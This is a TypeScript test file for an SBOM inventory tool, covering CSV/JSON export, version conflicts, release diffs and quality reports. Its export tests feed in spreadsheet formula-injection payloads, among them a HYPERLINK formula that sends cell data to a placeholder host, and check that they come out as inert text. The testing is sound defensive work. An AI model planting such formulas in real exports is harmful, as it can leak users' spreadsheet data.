import { describe, expect, it } from 'vitest';
import { emptyFacets } from '../graph/search';
import { loadFixture, loadFixtureDocument, loadedFromText } from '../test-fixtures';
import type { WorkspaceState } from '../workspace/workspace';
import { addDocument, emptyWorkspace } from '../workspace/workspace';
import { findVersionConflicts, packageKey } from './conflicts';
import { diffCascades, diffToMarkdown, reachableDocs } from './diff';
import { inventoryRows, inventoryToCsv, inventoryToJson, sortInventory } from './inventory';
import { documentQuality } from './quality';

function loadAll(...names: string[]): WorkspaceState {
  let ws = emptyWorkspace;
  for (const name of names) ws = addDocument(ws, loadFixtureDocument(name)).workspace;
  return ws;
}

function tagValueDoc(name: string, packages: [name: string, version: string, purl?: string][]): string {
  const lines = [
    'SPDXVersion: SPDX-2.3',
    'SPDXID: SPDXRef-DOCUMENT',
    `DocumentName: ${name}`,
    `DocumentNamespace: https://example.org/spdxdocs/${name}`,
  ];
  packages.forEach(([pkgName, version, purl], i) => {
    lines.push(
      `PackageName: ${pkgName}`,
      `SPDXID: SPDXRef-P${i}`,
      `PackageVersion: ${version}`,
      'PackageDownloadLocation: NOASSERTION',
    );
    if (purl) lines.push(`ExternalRef: PACKAGE-MANAGER purl ${purl}`);
  });
  return lines.join('\n') + '\n';
}

describe('inventory', () => {
  const ws = loadAll('cascade/leaf.spdx.json', 'cascade/mid.spdx', 'cascade/auth.spdx', 'cascade/root.spdx');
  const packagesOnly = { ...emptyFacets, kinds: new Set(['package'] as const) };

  it('aggregates packages across all documents', () => {
    const rows = inventoryRows(ws, '', packagesOnly);
    expect(rows).toHaveLength(7);
    expect(rows.map((r) => r.docName)).toContain('acme-platform');
  });

  it('sorts by column', () => {
    const rows = sortInventory(inventoryRows(ws, '', packagesOnly), 'name', 'asc');
    expect(rows[0]!.element.name).toBe('auth-service');
    const desc = sortInventory(rows, 'name', 'desc');
    expect(desc[0]!.element.name).toBe('webstack');
  });

  it('escapes CSV fields with commas and quotes', () => {
    const tricky = loadedFromText(
      'tricky.spdx',
      tagValueDoc('tricky', [['weird, "pkg"', '1.0.0']]),
    );
    const wsr = addDocument(emptyWorkspace, tricky).workspace;
    const csv = inventoryToCsv(inventoryRows(wsr, '', emptyFacets));
    expect(csv).toContain('"weird, ""pkg"""');
    expect(csv.split('\r\n')[0]).toBe('name,version,license,supplier,purpose,purl,spdxId,kind,document');
  });

  it('exports a formula from the SBOM as text, npm scopes and plain values unchanged', () => {
    const hostile = loadedFromText(
      'hostile.spdx',
      tagValueDoc('hostile', [
        ['=HYPERLINK("http://example.org/?"&A1,"click")', '1.0.0'],
        ['@types/node', '20.11.0', 'pkg:npm/%40types/node@20.11.0'],
        ['-2+3', '+1'],
        ['left-pad', '1.3.0', 'pkg:npm/left-pad@1.3.0'],
      ]),
    );
    const wsh = addDocument(emptyWorkspace, hostile).workspace;
    const rows = inventoryRows(wsh, '', emptyFacets);
    const lines = inventoryToCsv(rows).split('\r\n');
    expect(lines).toContain(`"'=HYPERLINK(""http://example.org/?""&A1,""click"")",1.0.0,,,,,SPDXRef-P0,package,hostile`);
    expect(lines).toContain('@types/node,20.11.0,,,,pkg:npm/%40types/node@20.11.0,SPDXRef-P1,package,hostile');
    expect(lines).toContain("'-2+3,'+1,,,,,SPDXRef-P2,package,hostile");
    expect(lines).toContain('left-pad,1.3.0,,,,pkg:npm/left-pad@1.3.0,SPDXRef-P3,package,hostile');

    // A scope whose parts read as cells: text, like any formula.
    const cells = loadedFromText('cells.spdx', tagValueDoc('cells', [['@a1/b1', '1.0.0'], ['@A1-B2.5/C1', '1.0.0']]));
    const cellLines = inventoryToCsv(inventoryRows(addDocument(emptyWorkspace, cells).workspace, '', emptyFacets)).split('\r\n');
    expect(cellLines.filter((line) => line.startsWith("'@a1/b1,1.0.0,") || line.startsWith("'@A1-B2.5/C1,1.0.0,"))).toHaveLength(2);

    // The VEX overlay columns come from another untrusted document.
    const leftPad = rows.find((r) => r.element.name === 'left-pad')!;
    const finding = {
      vulnerability: '=1+1',
      status: 'affected',
      source: 'vex.json',
      sourceFile: 'vex.json',
      viaSubcomponent: false,
      matchedBy: 'purl',
    } as const;
    const withVex = inventoryToCsv([leftPad], new Map([[leftPad.element.id, [finding]]])).split('\r\n');
    expect(withVex[1]).toBe("left-pad,1.3.0,,,,pkg:npm/left-pad@1.3.0,SPDXRef-P3,package,hostile,affected,'=1+1 (affected)");
  });

  it('carries occurrences: a count column in CSV and the list in JSON, only when a row has them', () => {
    const cbom = loadedFromText('cbomkit-style.cbom.json', loadFixture('cdx/cbomkit-style.cbom.json'));
    const rows = inventoryRows(addDocument(emptyWorkspace, cbom).workspace, '', emptyFacets);
    const lines = inventoryToCsv(rows).split('\r\n');
    expect(lines[0]).toBe('name,version,license,supplier,purpose,purl,spdxId,kind,document,occurrences');
    expect(lines.find((line) => line.startsWith('AES,'))).toMatch(/,3$/);
    const json = JSON.parse(inventoryToJson(rows)) as { name: string; occurrences?: { location: string; line?: number }[] }[];
    expect(json.find((row) => row.name === 'RSA-2048')!.occurrences).toEqual([
      { location: 'core/src/main/java/com/acme/payments/jwt/JwkParser.java', line: 136, offset: 28, additionalContext: 'java.security.KeyFactory#getInstance(Ljava/lang/String;)Ljava/security/KeyFactory;' },
      { location: 'core/src/main/java/com/acme/payments/jwt/KeyRotation.java', line: 64, offset: 40, additionalContext: 'java.security.KeyPairGenerator#getInstance(Ljava/lang/String;)Ljava/security/KeyPairGenerator;' },
    ]);
    // An SBOM without occurrences keeps its columns as they were.
    const plain = inventoryRows(loadAll('syft-style.spdx.json'), '', emptyFacets);
    expect(inventoryToCsv(plain).split('\r\n')[0]).toBe('name,version,license,supplier,purpose,purl,spdxId,kind,document');
    expect(JSON.parse(inventoryToJson(plain))[0]).not.toHaveProperty('occurrences');
  });

  it('carries origin statements and a property count only when a row states them', () => {
    const origin = loadedFromText('origin.cdx.json', loadFixture('cdx/origin.cdx.json'));
    const rows = inventoryRows(addDocument(emptyWorkspace, origin).workspace, '', emptyFacets);
    const lines = inventoryToCsv(rows).split('\r\n');
    expect(lines[0]).toBe('name,version,license,supplier,purpose,purl,spdxId,kind,document,supplier_country,originator,originator_country,properties');
    expect(lines.find((line) => line.startsWith('acme-ui-kit,'))).toMatch(/,ACME Corp,.*,Germany,,,$/);
    expect(lines.find((line) => line.startsWith('pdf-render,'))).toMatch(/,,ECME Labs AG \(oss@ecme-labs\.example\),CH,$/);
    expect(lines.find((line) => line.startsWith('ecme-auth,'))).toMatch(/,AT,,,3$/);
    const json = JSON.parse(inventoryToJson(rows)) as Record<string, unknown>[];
    expect(json.find((row) => row.name === 'acme-portal')).toMatchObject({ supplier: 'ACME Corp', supplierCountry: 'DE' });
    expect(json.find((row) => row.name === 'pdf-render')).toMatchObject({ originator: 'ECME Labs AG (oss@ecme-labs.example)', originatorCountry: 'CH' });
    expect(json.find((row) => row.name === 'ecme-auth')!.properties).toHaveLength(3);
    expect(json.find((row) => row.name === 'legacy-shim')).not.toHaveProperty('supplierCountry');

    const hostile = loadedFromText(
      'h.cdx.json',
      JSON.stringify({ bomFormat: 'CycloneDX', specVersion: '1.6', components: [{ type: 'library', name: 'x', supplier: { name: 'S', address: { country: '=1+1' } } }] }),
    );
    const hostileRow = inventoryToCsv(inventoryRows(addDocument(emptyWorkspace, hostile).workspace, '', emptyFacets)).split('\r\n')[1];
    expect(hostileRow).toContain(",'=1+1,");
  });

  it('carries the value of key material in no export', () => {
    // relatedCryptoMaterialProperties.value may be a private key; the reader copies it into no field.
    const secret = 'MIIEvQIBADANBgkqhkiG9w0BAQEFAASC';
    const bom = JSON.stringify({
      bomFormat: 'CycloneDX',
      specVersion: '1.7',
      version: 1,
      components: [
        {
          type: 'cryptographic-asset',
          'bom-ref': 'key',
          name: 'signing key',
          cryptoProperties: { assetType: 'related-crypto-material', relatedCryptoMaterialProperties: { type: 'private-key', value: secret } },
        },
      ],
    });
    const rows = inventoryRows(addDocument(emptyWorkspace, loadedFromText('key.cbom.json', bom)).workspace, '', emptyFacets);
    expect(rows.map((row) => row.element.name)).toEqual(['signing key']);
    expect(inventoryToCsv(rows)).not.toContain(secret);
    expect(inventoryToJson(rows)).not.toContain(secret);
  });
});

describe('version conflicts', () => {
  it('groups by purl identity and reports multi-version packages', () => {
    const a = loadedFromText(
      'imgA.spdx',
      tagValueDoc('imgA', [
        ['openssl', '3.3.2', 'pkg:apk/alpine/openssl@3.3.2'],
        ['zlib', '1.3.1', 'pkg:apk/alpine/zlib@1.3.1'],
      ]),
    );
    const b = loadedFromText(
      'imgB.spdx',
      tagValueDoc('imgB', [
        ['openssl', '3.0.9', 'pkg:apk/alpine/openssl@3.0.9?distro=3.18'],
        ['zlib', '1.3.1', 'pkg:apk/alpine/zlib@1.3.1'],
      ]),
    );
    let ws = addDocument(emptyWorkspace, a).workspace;
    ws = addDocument(ws, b).workspace;

    const conflicts = findVersionConflicts(ws);
    expect(conflicts).toHaveLength(1);
    expect(conflicts[0]!.name).toBe('openssl');
    expect(conflicts[0]!.key).toBe('purl:pkg:apk/alpine/openssl');
    expect(conflicts[0]!.versions.map((v) => v.version)).toEqual(['3.0.9', '3.3.2']);
    expect(conflicts[0]!.total).toBe(2);
  });

  it('reports no conflicts for the example cascade fixtures', () => {
    const ws = loadAll('cascade/leaf.spdx.json', 'cascade/mid.spdx', 'cascade/root.spdx');
    expect(findVersionConflicts(ws)).toEqual([]);
  });
});

describe('cascade diff', () => {
  it('walks resolved references when collecting a side', () => {
    const ws = loadAll('cascade/leaf.spdx.json', 'cascade/mid.spdx', 'cascade/auth.spdx', 'cascade/root.spdx');
    const rootId = [...ws.documents.values()].find((d) => d.source.fileName === 'root.spdx')!.document.id;
    // root → mid (checksum) → leaf (namespace); auth stays unresolved.
    expect(reachableDocs(ws, rootId)).toHaveLength(3);
  });

  it('computes added, removed, and version changes between two releases', () => {
    const v1 = loadedFromText(
      'rel1.spdx',
      tagValueDoc('release-1', [
        ['foo', '1.0.0', 'pkg:npm/foo@1.0.0'],
        ['bar', '2.0.0', 'pkg:npm/bar@2.0.0'],
        ['same', '5.0.0', 'pkg:npm/same@5.0.0'],
      ]),
    );
    const v2 = loadedFromText(
      'rel2.spdx',
      tagValueDoc('release-2', [
        ['foo', '1.1.0', 'pkg:npm/foo@1.1.0'],
        ['baz', '0.1.0', 'pkg:npm/baz@0.1.0'],
        ['same', '5.0.0', 'pkg:npm/same@5.0.0'],
      ]),
    );
    let ws = addDocument(emptyWorkspace, v1).workspace;
    ws = addDocument(ws, v2).workspace;
    const [aId, bId] = ws.order;

    const diff = diffCascades(ws, aId!, bId!);
    expect(diff.added.map((e) => e.name)).toEqual(['baz']);
    expect(diff.removed.map((e) => e.name)).toEqual(['bar']);
    expect(diff.changed.map((c) => c.name)).toEqual(['foo']);
    expect(diff.changed[0]!.a.versions).toEqual(['1.0.0']);
    expect(diff.changed[0]!.b.versions).toEqual(['1.1.0']);
    expect(diff.unchanged).toBe(1);

    const markdown = diffToMarkdown(diff, 'release-1', 'release-2');
    expect(markdown).toContain('### Added (1)');
    expect(markdown).toContain('- **foo** 1.0.0 to 1.1.0');
  });

  const checksumDoc = (name: string, packages: [name: string, version: string, sha: string][]) => {
    const lines = [
      'SPDXVersion: SPDX-2.3',
      'SPDXID: SPDXRef-DOCUMENT',
      `DocumentName: ${name}`,
      `DocumentNamespace: https://example.org/spdxdocs/${name}`,
    ];
    packages.forEach(([pkgName, version, sha], i) => {
      lines.push(
        `PackageName: ${pkgName}`,
        `SPDXID: SPDXRef-P${i}`,
        `PackageVersion: ${version}`,
        'PackageDownloadLocation: NOASSERTION',
        `PackageChecksum: SHA256: ${sha}`,
      );
    });
    return lines.join('\n') + '\n';
  };

  it('flags same version but different bytes as a digest-only change', () => {
    const v1 = loadedFromText('d1.spdx', checksumDoc('deliv-1', [['gateway', '2.1.0', 'aa'.repeat(32)]]));
    const v2 = loadedFromText('d2.spdx', checksumDoc('deliv-2', [['gateway', '2.1.0', 'bb'.repeat(32)]]));
    let ws = addDocument(emptyWorkspace, v1).workspace;
    ws = addDocument(ws, v2).workspace;
    const [aId, bId] = ws.order;

    const diff = diffCascades(ws, aId!, bId!);
    expect(diff.changed).toHaveLength(1);
    expect(diff.changed[0]!.reasons).toEqual(['digest']);
    expect(diff.changed[0]!.a.digests).toEqual([`SHA256:${'aa'.repeat(32)}`]);
    expect(diff.unchanged).toBe(0);

    const markdown = diffToMarkdown(diff, 'deliv-1', 'deliv-2');
    expect(markdown).toContain('(content changed, same version)');
  });

  it('reports both reasons when version AND bytes changed', () => {
    const v1 = loadedFromText('d1.spdx', checksumDoc('deliv-1', [['gateway', '2.1.0', 'aa'.repeat(32)]]));
    const v2 = loadedFromText('d2.spdx', checksumDoc('deliv-2', [['gateway', '2.2.0', 'bb'.repeat(32)]]));
    let ws = addDocument(emptyWorkspace, v1).workspace;
    ws = addDocument(ws, v2).workspace;
    const diff = diffCascades(ws, ws.order[0]!, ws.order[1]!);
    expect(diff.changed[0]!.reasons).toEqual(['version', 'digest']);
  });

  it('never judges digests when one side has no checksums', () => {
    const v1 = loadedFromText('d1.spdx', checksumDoc('deliv-1', [['gateway', '2.1.0', 'aa'.repeat(32)]]));
    const v2 = loadedFromText('d2.spdx', tagValueDoc('deliv-2', [['gateway', '2.1.0']]));
    let ws = addDocument(emptyWorkspace, v1).workspace;
    ws = addDocument(ws, v2).workspace;
    const diff = diffCascades(ws, ws.order[0]!, ws.order[1]!);
    expect(diff.changed).toHaveLength(0);
    expect(diff.unchanged).toBe(1);
  });
});

describe('packageKey with extraIdentity', () => {
  it('keeps same-named artifacts with different extraIdentity apart', () => {
    const base = {
      id: 'e1' as never,
      documentId: 'd' as never,
      spdxId: 'SPDXRef-a',
      kind: 'package' as const,
      name: 'config',
      raw: { kind: 'json' as const, value: {} },
    };
    const linux = { ...base, ocm: { role: 'resource' as const, extraIdentity: { os: 'linux', arch: 'amd64' } } };
    const darwin = { ...base, ocm: { role: 'resource' as const, extraIdentity: { arch: 'arm64', os: 'darwin' } } };
    const plain = { ...base };
    expect(packageKey(linux)).not.toBe(packageKey(darwin));
    expect(packageKey(linux)).not.toBe(packageKey(plain));
    // Key order inside extraIdentity must not matter.
    const linuxReordered = { ...base, ocm: { role: 'resource' as const, extraIdentity: { arch: 'amd64', os: 'linux' } } };
    expect(packageKey(linux)).toBe(packageKey(linuxReordered));
  });
});

describe('quality report', () => {
  it('summarizes NTIA-style coverage for a clean document', () => {
    const ws = loadAll('minimal.spdx');
    const loaded = [...ws.documents.values()][0]!;
    const report = documentQuality(ws, loaded);
    expect(report.document).toEqual({
      hasNamespace: true,
      hasCreated: true,
      hasCreators: true,
      hasRelationships: true,
    });
    expect(report.packages).toMatchObject({ total: 2, withVersion: 2, withUniqueId: 1, withLicense: 1 });
    expect(report.issues).toEqual({
      danglingLocalRefs: 0,
      unresolvedStructuralRefs: 0,
      duplicateSpdxIds: 0,
    });
  });

  it('counts dangling refs, unresolved structural refs, and duplicates', () => {
    const ws = loadAll('quirks.spdx');
    const loaded = [...ws.documents.values()][0]!;
    const report = documentQuality(ws, loaded);
    // CONTAINS SPDXRef-Package-dup exists; DocumentRef targets are external,
    // but nothing points at a missing local id in quirks.spdx.
    expect(report.issues.danglingLocalRefs).toBe(0);
    // NOSPACE, SPACED, NOCHECKSUM and MISSING are referenced by relationships
    // and unresolved; ORPHAN is informational.
    expect(report.issues.unresolvedStructuralRefs).toBe(3);
    expect(report.issues.duplicateSpdxIds).toBe(1);

    const dangling = loadedFromText(
      'dangling.spdx',
      tagValueDoc('dangling', [['ok', '1.0.0']]) + 'Relationship: SPDXRef-P0 CONTAINS SPDXRef-ghost\n',
    );
    const ws2 = addDocument(emptyWorkspace, dangling).workspace;
    const report2 = documentQuality(ws2, [...ws2.documents.values()][0]!);
    expect(report2.issues.danglingLocalRefs).toBe(1);
  });
});
